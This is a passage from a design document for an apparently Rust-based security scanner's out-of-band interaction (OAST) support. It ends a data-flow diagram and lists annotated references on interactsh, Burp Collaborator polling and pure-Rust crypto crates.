    DRAIN[drain_and_correlate after run_scan] -->|poll| CBK
    DRAIN -->|correlate token_id| REG
    DRAIN -->|append Findings + reconcile family_coverage| RPT[ScanReport]
  end
  RS --> RPT
  RPT --> OUT[JSON / NDJSON / SARIF - reused, no new code]
```

- **Probe egress → harness → target** (gated, monopoly intact).
- **Target → collaborator** is the out-of-band signal (never through us).
- **Us → collaborator** (register/poll) is a separate, origin-locked client in `src/oast/`, outside the
  detect send-monopoly by design + explicit carve-out.

---

## External references

- **[I-arch] interactsh client/server architecture** (registration: local RSA keypair, correlation-id =
  20-char preamble + 13-char nonce = 33 chars as subdomain; async polling ~5 s by
  correlation-id+secret; server extracts corr-id from subdomain; deregister POST): ProjectDiscovery /
  Black Lantern Security writeups — https://blog.projectdiscovery.io/interactsh-the-oob-interaction-gathering-server/ ,
  https://www.blacklanternsecurity.com/2022-08-16-interactsh/
- **[I-crypto] interactsh hybrid crypto** (RSA-4096 OAEP-SHA256 wraps AES-256 key; AES-256-CFB (IV
  prepended) / GCM data; base64; poll JSON `{correlation-id, encrypted-aes-key, encrypted-data}`):
  https://dev.to/ (interactsh client crypto walkthrough) + ProjectDiscovery docs (as above). Verify exact
  mode against the live server at build time.
- **[I-corr] correlation via subdomain** — same ProjectDiscovery/BLS refs.
- **[B-poll] Burp Collaborator OAST polling model** (unique subdomain payloads from a hashed secret;
  target triggers DNS/HTTP/SMTP interaction; client polls ~60 s or "poll now"; correlate → report;
  detects blind SQLi/SSRF/OOB cmdi/blind XSS): PortSwigger —
  https://portswigger.net/burp/documentation/collaborator ,
  https://appsec.guide/docs/burp/ (Burp Collaborator explainer)
- **[C-rust] pure-Rust crypto for musl** (`aes-gcm` pure-Rust, NCC-audited, no OpenSSL/C; `rsa` pure-Rust
  but **RUSTSEC-2023-0071 Marvin timing attack**; both musl-static clean; `ring` is NOT pure-Rust
  (BoringSSL) and exposes no RSA-OAEP decryption): RustCrypto — https://github.com/RustCrypto/RSA ,
  https://github.com/RustCrypto/AEADs , RUSTSEC-2023-0071 https://rustsec.org/advisories/RUSTSEC-2023-0071.html
- **OWASP OOB / blind injection background:** WSTG — https://owasp.org/www-project-web-security-testing-guide/
